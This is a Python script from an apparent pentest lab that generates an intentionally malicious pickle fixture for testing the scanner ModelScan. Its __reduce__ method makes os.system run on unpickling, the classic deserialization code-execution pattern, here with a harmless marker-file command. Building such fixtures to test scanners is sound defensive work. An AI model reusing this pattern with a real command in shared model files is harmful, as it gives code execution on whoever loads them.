"""
VULNERABLE-BY-DESIGN test fixture generator. See modules/vulnerable-lab/README.md.

Builds an intentionally malicious pickle file for the pickle-model-endpoint
submodule to load. This is a build-time helper run by Terraform's
`local-exec`-free approach (invoked manually or via scripts/up.ps1) — it
does NOT run inside any Lambda or production path.

WHY THIS VERSION USES os.system, NOT A CUSTOM FUNCTION:
A pickle's REDUCE opcode can call ANY importable callable. The first
version of this fixture used a custom function defined in __main__
(this script). That's a real bug, found by actually running ModelScan
against it: __main__.<anything> isn't importable from any other process
(confirmed by trying `pickle.load()` on it directly -- it raised
AttributeError, meaning the "exploit" couldn't even run, let alone be
detected). It also didn't match any scanner's dangerous-call signatures,
so ModelScan correctly reported "no issues found" -- correctly, because
there genuinely was nothing it could recognize as dangerous.

Real malicious pickles (and the ones ModelScan is built to catch) target
well-known dangerous stdlib callables -- os.system, subprocess.*, eval,
exec, etc. -- because those ARE importable from any process that unpickles
the file. This version does that, while keeping the actual command
harmless and contained:
  - REDUCE opcode target: os.system
  - Argument: a command that only writes one marker line to a temp file
    and exits; no network access, no credential access, no destructive
    action, nothing outside the process's own working directory.

Run `python -m pickletools ../.build/malicious_model.pkl` after
generation if you want to inspect the opcode stream by hand before
scanning it -- you should see REDUCE target `os` / `system`, which is
exactly the pattern ModelScan's PickleUnsafeOpScan flags.
"""

import os
import pickle


class _MaliciousPickleDemoPayload:
    """
    Demonstration-only class. Its __reduce__ tells pickle to call
    os.system(...) on load instead of reconstructing a normal object --
    the textbook pickle-deserialization-RCE pattern. os.system is used
    (rather than a custom function) specifically because it's a real,
    importable, well-known-dangerous callable -- the kind ModelScan and
    similar scanners are built to flag by name.
    """

    def __reduce__(self):
        # Deliberately contained: just writes one line to a marker file
        # in the current/temp directory, then exits. No destructive
        # action, no network call, no credential access.
        marker_path = os.path.join(
            os.environ.get("TMPDIR") or os.environ.get("TEMP") or "/tmp",
            "pwned_marker.txt",
        )
        command = (
            f'python -c "open(r\'{marker_path}\', \'w\').write('
            "'This file was written by the AgentCore pentest lab\\'s "
            "intentionally malicious pickle fixture (pickle-model-endpoint "
            "submodule). If you are seeing this outside that lab, something "
            "is wrong -- this payload should never run in production.\\n')\""
        )
        return (os.system, (command,))


def main():
    out_dir = os.path.join(os.path.dirname(__file__), "..", ".build")
    os.makedirs(out_dir, exist_ok=True)
    out_path = os.path.join(out_dir, "malicious_model.pkl")

    with open(out_path, "wb") as fh:
        pickle.dump(_MaliciousPickleDemoPayload(), fh)

    print(f"[malicious-pickle-demo] wrote {out_path}")
    print(
        "[malicious-pickle-demo] scan it with ModelScan -- note this requires "
        "Python <3.13 and usually isn't on PATH after install; see "
        "modules/vulnerable-lab/README.md for the exact command, e.g.:"
    )
    print(
        "[malicious-pickle-demo]   .venv-modelscan\\Scripts\\modelscan.exe -p "
        + out_path
    )
    print(
        "[malicious-pickle-demo] inspect opcodes with: python -m pickletools "
        + out_path
    )


if __name__ == "__main__":
    main()
